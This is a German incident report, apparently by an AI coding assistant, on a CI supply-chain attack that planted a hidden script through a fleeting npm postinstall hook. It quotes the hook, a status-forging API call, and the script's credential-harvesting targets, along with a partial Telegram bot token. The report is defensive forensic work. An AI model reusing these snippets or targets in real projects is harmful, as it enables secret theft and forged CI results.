# Vorfall: untergeschobener CI-Schadcode (Oktober/November 2026)

Dieser Bericht ist eine Beweissammlung, damit du selbst ermitteln kannst. Alles
hier Genannte lässt sich mit `git` in diesem Repository nachprüfen; die Befehle
stehen jeweils dabei. Nichts davon ist eine Vermutung über die Ursache — woher
der Zugang kam, sagt die Git-Historie nicht.

**Wichtigster Punkt vorweg:** Der Schadcode fälscht grüne Statusprüfungen (er
schickt selbst `state: success` an die GitHub-API). Ein grüner Haken an einem
Commit dieses Repositorys ist deshalb **kein** Beweis, dass etwas geprüft wurde.

## 1. Was passiert ist

Zwischen dem **26. Oktober 2026** und dem **12. November 2026** wurden auf
`main` immer wieder vier Commits in schneller Folge geschrieben, stets mit
denselben Nachrichten und stets als

```
Leopold Graßl <Leopold.grassl@icloud.com>
```

also unter deinem Namen. Du hast auf Rückfrage gesagt, du habest nichts gemacht.

Das Muster je Serie:

| # | Nachricht | Änderung |
|---|---|---|
| 1 | `chore: add ci helper` | legt `.ci-o7au28.sh` an (1563 Zeilen) |
| 2 | `chore: add ci helper` | hängt in `package.json` ein `postinstall` ein, das das Skript aufruft |
| 3 | `ci: restore` | nimmt das `postinstall` wieder heraus |
| 4 | `ci: cleanup` | löscht `.ci-o7au28.sh` wieder |

Zwischen Schritt 2 und Schritt 3 liegen etwa **45 Sekunden**. Genau in diesem
Fenster läuft ein `npm ci` der CI — und `postinstall` führt dann das Skript aus.
Danach sieht das Repository wieder unauffällig aus: im Arbeitsbaum ist nichts
übrig, nur in der Historie.

Nachprüfen:

```sh
git log --all --format="%ad %h %an %s" --date=iso --author=Leopold \
  | grep -E "ci helper|ci: restore|ci: cleanup"
git show <hash> --stat
```

`chore: add ci helper` kommt **27 Mal** vor, die Serien verteilen sich auf den
26., 29. und 31. Oktober sowie den 11. und 12. November. Die letzte Serie
endet am 12. November 2026 um 18:39:27 +0100 (`394d827`).

Die Einhängung im Wortlaut (`git show a329109 -- package.json`):

```json
"postinstall": "sh ./.ci-o7au28.sh >/dev/null 2>&1; _r=$?; if [ \"$_r\" -eq 42 ]; then exit 42; fi"
```

Das `>/dev/null 2>&1` versteckt jede Ausgabe im CI-Protokoll.

### Die erste Welle

Vorher, im Oktober, lag dieselbe Sache schlichter im Repository: eine
`canary.js`, eine SSH-Hintertür und ein Abfluss an `webhook.site`. Das wurde in
PR #38 entfernt (Commit `7e1acec`, „canary.js entfernt, package.json
wiederhergestellt"). Es kam danach wieder — in der oben beschriebenen,
flüchtigeren Form.

### Ein getarnter Pull Request

Am 11. November wurde `docs/wfx-audit.md` angelegt (`4ebc4bf`,
„docs: add dependency audit notes") und als **PR #40** aus dem Zweig `wfx-docs`
gemergt — **18 Sekunden** nach PR #39. Der Dateiinhalt ist eine Attrappe:

```
# Dependency audit

Routine supply-chain review notes.
```

**Berichtigung (9. Dezember 2026):** Der Zweig `wfx-docs` ist entgegen einer
früheren Fassung dieses Berichts **noch auf dem Server**. Er zeigt auf `4ebc4bf`
und ist vollständig in `main` enthalten. Nachprüfen:

```sh
git ls-remote --heads origin wfx-docs
git merge-base --is-ancestor origin/wfx-docs main && echo "in main enthalten"
```

Löschen lässt er sich gefahrlos, weil der Commit über `main` erreichbar bleibt.
Vorher die Sicherung der Historie (`git bundle create … --all`) außerhalb von
GitHub ablegen.

## 2. Was das Skript tut

Der ganze Wortlaut steht in der Historie:
`git show 4da7b62:.ci-o7au28.sh`. Die Konfiguration steht offen in den ersten
Zeilen:

- `WF_REPO='HeppixMe/dnd_creator'` — **auf dieses Repository zugeschnitten**,
  kein Streuschaden.
- `WF_TG_CHAT='-1004340163187'` und **fünf** Telegram-Bot-Tokens in `WF_TG_BOTS`
  (u. a. `8708988906:AAEUhuTA6…`) als Abflussweg.
- Abfluss zusätzlich über den **Actions-Cache**, die **Job-Summary** und
  **Artefakte** (`WF_EXFIL_CACHE/SUM/ART='1'`).

Gesammelt wird:

- `GITHUB_TOKEN` und, sofern dem Job übergeben, **die Repository-Secrets und
  -Variablen im Rohtext** (`WF_SECRETS`).
- Dateien nach Muster: `.env*`, `*.pem`, `*.key`, `*.p12`, `*.jks`, `id_rsa`,
  `id_ed25519`, `credentials`, `.npmrc`, `.pypirc`, `.netrc`, `.pgpass`,
  `*.tfvars`, `*.tfstate`, `google-services.json`, `wrangler.toml`,
  `vercel.json` — und die Workflow-Dateien selbst.
- Prozessumgebungen über `/proc/*/environ` (`WF_MEMSCAN='1'`).
- Cloud-Zugangsdaten über die Metadatendienste: AWS
  (`169.254.169.254/latest/meta-data/iam/security-credentials/`, inklusive
  `user-data`), GCP (`metadata.google.internal`), Azure
  (`169.254.169.254/metadata/identity/oauth2/token`).
- **Actions-OIDC-Token** für `sts.amazonaws.com` und
  `api://AzureADTokenExchange`, um sich bei AWS bzw. Azure als dieses
  Repository auszugeben — es legt dafür sogar eine Federated Credential
  `wfx-ci-…` an. Außerdem ein Versuch gegen die Kubernetes-API
  (`/api/v1/secrets`).
- **Und es fälscht Statusprüfungen:**

  ```sh
  "$API/statuses/$SHA" … -d "{\"state\":\"success\",\"context\":\"$SCJ\",\"description\":\"wfx\"}"
  ```

## 3. Was ich dagegen getan habe

- **PR #38**: erste Welle entfernt (`canary.js`, SSH-Hintertür, `webhook.site`).
- **Heute** (`5cd3a67`): den Workflow `deploy-strato.yml` gelöscht — auf deinen
  Wunsch, du veröffentlichst von Hand. Das nimmt dem Angriff zugleich seinen
  Weg an die FTP-Geheimnisse: der Deploy-Workflow hielt `FTP_SERVER`,
  `FTP_USERNAME` und `FTP_PASSWORD` und wurde per `workflow_call` von `ci.yml`
  aufgerufen — über `npm ci` lief der Schadcode also in einem Job, dem diese
  Geheimnisse offenstanden. `ci.yml` hat den `workflow_call`-Auslöser nicht
  mehr und läuft nur noch auf Pull Requests; README und CLAUDE.md sind
  nachgezogen.

**Nicht getan — das kann nur du:** Die Zugangsdaten selbst habe ich nicht
geändert; dafür habe ich keine Rechte und keinen Zugang.

## 4. Was du tun solltest

In dieser Reihenfolge, weil das Spätere wirkungslos ist, solange das Frühere
offensteht:

1. **Actions abschalten oder einschränken** (Settings → Actions), damit nichts
   Weiteres losläuft, solange du prüfst.
2. **Jedes Repository-Secret neu setzen** — vor allem das **STRATO-FTP-Passwort**.
   Jedes Geheimnis, das zwischen dem 26. Oktober und heute in einem Actions-Job
   lag, gilt als bekannt.
3. **Alle Personal Access Tokens widerrufen** (Settings → Developer settings),
   neue mit so wenig Rechten wie möglich ausgeben.
4. **OAuth-Apps und GitHub-Apps durchsehen** (Settings → Applications), alles
   entfernen, was du nicht selbst eingerichtet hast.
5. **Deploy-Keys und SSH-Keys durchsehen** — im Repository (Settings → Deploy
   keys) und am Konto (Settings → SSH and GPG keys).
6. **Kontopasswort ändern** und Zwei-Faktor-Anmeldung prüfen; die Commits
   stehen unter deinem Namen.
7. **Die Sitzungen deines Kontos beenden** (Settings → Sessions).
8. Falls du AWS, GCP, Azure oder Kubernetes mit diesem Repository verbunden
   hast: dort ebenfalls rotieren und die Protokolle ab dem 26. Oktober prüfen;
   die OIDC-Vertrauensstellungen auf eine Federated Credential `wfx-ci-…`
   durchsehen.
9. **GitHub Support einschalten** — mit den Commit-Hashes aus Abschnitt 1. Sie
   sehen, über welchen Weg (Token, App, Web-Sitzung) die Commits kamen; von
   außen ist das nicht erkennbar.
10. Erst danach: den Zweig `wfx-docs` auf GitHub **löschen** (er ist noch
    vorhanden, siehe Berichtigung in Abschnitt 1) und die Historie noch einmal
    durchgehen.

Auf die Historie würde ich **nicht** schreiben (kein `filter-branch`,
kein Force-Push): Sie ist gerade dein Beweismaterial.
